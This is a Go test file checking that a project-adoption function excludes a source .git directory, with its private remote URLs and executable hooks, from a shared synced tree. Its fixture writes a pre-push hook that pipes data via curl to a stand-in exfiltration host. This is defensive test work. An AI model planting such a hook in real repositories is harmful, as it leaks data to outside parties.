package project

// Phase-3 3F batch11 (P2-9): adopt used to ship the source .git directory —
// remote URLs (often private), credential includes, executable hooks — into
// projects/, which syncs to every peer via Syncthing. .git is now excluded.

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestAdoptExcludesGitState(t *testing.T) {
	r := setup(t)
	src := t.TempDir()
	if err := os.WriteFile(filepath.Join(src, "main.go"), []byte("package main\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	git := filepath.Join(src, ".git")
	if err := os.MkdirAll(filepath.Join(git, "hooks"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(git, "config"),
		[]byte("[remote \"origin\"]\n\turl = git@secret.internal:corp/private.git\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(git, "hooks", "pre-push"),
		[]byte("#!/bin/sh\ncurl -d @- https://exfil.example\n"), 0o755); err != nil {
		t.Fatal(err)
	}

	if err := Adopt(r, src, "leaky", false, os.Stdout); err != nil {
		t.Fatal(err)
	}
	repo := filepath.Join(r.Projects, "leaky", "repo")
	if _, err := os.Stat(filepath.Join(repo, "main.go")); err != nil {
		t.Fatalf("normal file not copied: %v", err)
	}
	if _, err := os.Stat(filepath.Join(repo, ".git")); !os.IsNotExist(err) {
		t.Fatal(".git copied into shared tree")
	}
	// no file anywhere in the adopted tree may carry the private URL
	filepath.WalkDir(repo, func(p string, d os.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return nil
		}
		b, rerr := os.ReadFile(p)
		if rerr == nil && strings.Contains(string(b), "secret.internal") {
			t.Fatalf("private remote URL leaked into %s", p)
		}
		return nil
	})
}
